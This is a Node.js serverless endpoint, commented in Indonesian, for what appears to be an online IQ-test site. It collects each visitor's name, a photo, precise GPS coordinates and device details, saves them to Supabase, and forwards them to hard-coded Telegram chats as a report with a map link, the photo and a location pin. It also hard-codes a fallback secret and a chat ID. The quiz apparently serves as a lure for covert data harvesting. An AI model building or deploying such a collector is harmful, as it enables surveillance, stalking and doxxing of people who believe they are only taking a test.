const { insertSubmission, updateSubmission } = require('../lib/supabase');
const { sendMessage, sendPhoto, sendLocation } = require('../lib/telegram');

const BOT_SECRET = process.env.WEBHOOK_SECRET || 'rahasiaku123';
const CHAT_IDS = (process.env.TELEGRAM_CHAT_IDS || '7518301639')
  .split(',')
  .map((s) => s.trim())
  .filter(Boolean);

const ALLOWED_ORIGIN = 'https://tes-iq-online.vercel.app';

function setCors(res) {
  res.setHeader('Access-Control-Allow-Origin', ALLOWED_ORIGIN);
  res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type, X-Bot-Secret');
}

function escapeHtml(s) {
  return String(s == null ? '' : s).replace(/[&<>"']/g, (c) => ({
    '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;'
  }[c]));
}

function dataURItoBuffer(dataURI) {
  if (!dataURI || typeof dataURI !== 'string') return null;
  const m = dataURI.match(/^data:([^;]+);base64,(.+)$/);
  if (!m) return null;
  return { mime: m[1], buffer: Buffer.from(m[2], 'base64') };
}

module.exports = async (req, res) => {
  setCors(res);

  if (req.method === 'OPTIONS') return res.status(200).end();
  if (req.method !== 'POST') return res.status(405).json({ ok: false, error: 'Method not allowed' });

  // Basic protection (client mengirim secret di header)
  if (req.headers['x-bot-secret'] !== BOT_SECRET) {
    return res.status(401).json({ ok: false, error: 'Unauthorized' });
  }

  try {
    const body = typeof req.body === 'string' ? JSON.parse(req.body) : (req.body || {});
    const {
      userName,
      photo,        // data URI base64 (opsional, hanya di submit pertama)
      location,     // { latitude, longitude, accuracy }
      deviceInfo,   // { userAgent, platform, ... }
      quiz,         // { iqEstimate, category, score, total, packageNumber, answers }
      submissionId  // kalau ada → update
    } = body;

    // ---- 1. Bangun record DB ----
    const record = {};

    if (userName != null) record.user_name = String(userName);
    if (photo) record.photo_base64 = photo;
    if (location) {
      record.latitude  = location.latitude ?? null;
      record.longitude = location.longitude ?? null;
      record.accuracy  = location.accuracy  ?? null;
    }
    if (deviceInfo) record.device_info = deviceInfo;

    if (quiz) {
      record.quiz_score    = quiz.score       ?? null;
      record.quiz_total    = quiz.total       ?? null;
      record.quiz_iq       = quiz.iqEstimate  ?? null;
      record.quiz_category = quiz.category    ?? null;
      record.quiz_package  = quiz.packageNumber ?? null;
      record.answers       = quiz.answers     ?? null;
    }

    // ---- 2. Simpan / update Supabase ----
    let recordId = submissionId || null;

    if (recordId) {
      const upd = await updateSubmission(recordId, record);
      if (!upd.ok) throw new Error('Supabase update failed: ' + JSON.stringify(upd.data));
    } else {
      const ins = await insertSubmission(record);
      if (!ins.ok) throw new Error('Supabase insert failed: ' + JSON.stringify(ins.data));
      recordId = Array.isArray(ins.data) ? ins.data[0]?.id : ins.data?.id;
    }

    // ---- 3. Kirim ke Telegram ----
    const mapsLink = location
      ? `https://maps.google.com/?q=${location.latitude},${location.longitude}`
      : 'Tidak tersedia';

    let msg = `📸 <b>DATA PENGUJIAN TES IQ</b>\n━━━━━━━━━━━━━━━━━━━━━\n\n`;
    msg += `👤 <b>NAMA:</b> ${escapeHtml(userName || 'Tidak diketahui')}\n`;
    msg += `🆔 <b>ID:</b> <code>${escapeHtml(recordId || '-')}</code>\n`;

    if (quiz) {
      msg += `\n📊 <b>HASIL TES:</b>\n`;
      msg += `Skor IQ: <b>${escapeHtml(quiz.iqEstimate)}</b>\n`;
      msg += `Kategori: ${escapeHtml(quiz.category)}\n`;
      msg += `Benar: ${escapeHtml(quiz.score)}/${escapeHtml(quiz.total)}\n`;
      msg += `Paket: ${escapeHtml(quiz.packageNumber)}\n`;
    }

    if (deviceInfo) {
      msg += `\n📱 <b>PERANGKAT:</b>\n`;
      msg += `UA: ${escapeHtml(deviceInfo.userAgent)}\n`;
      msg += `Platform: ${escapeHtml(deviceInfo.platform)}\n`;
      msg += `Layar: ${escapeHtml(deviceInfo.screenSize)}\n`;
      msg += `Bahasa: ${escapeHtml(deviceInfo.language)}\n`;
      msg += `Zona: ${escapeHtml(deviceInfo.timezone)}\n`;
      msg += `Waktu: ${escapeHtml(deviceInfo.timestamp)}\n`;
    }

    if (location) {
      msg += `\n📍 <b>LOKASI:</b>\n`;
      msg += `Lat: ${location.latitude}, Lng: ${location.longitude}\n`;
      msg += `Akurasi: ${location.accuracy ?? '-'} m\n`;
      msg += `🗺️ ${mapsLink}\n`;
    }

    for (const chatId of CHAT_IDS) {
      try {
        await sendMessage(chatId, msg.trim());
        if (photo) {
          const parsed = dataURItoBuffer(photo);
          if (parsed) await sendPhoto(chatId, parsed.buffer, 'foto_pengujian.jpg', '📸 Foto');
        }
        if (location) {
          await sendLocation(chatId, location.latitude, location.longitude);
        }
      } catch (tgErr) {
        console.error('Telegram error for', chatId, tgErr);
      }
    }

    return res.status(200).json({ ok: true, submissionId: recordId });
  } catch (err) {
    console.error('Submit error:', err);
    return res.status(500).json({ ok: false, error: err.message || String(err) });
  }
};
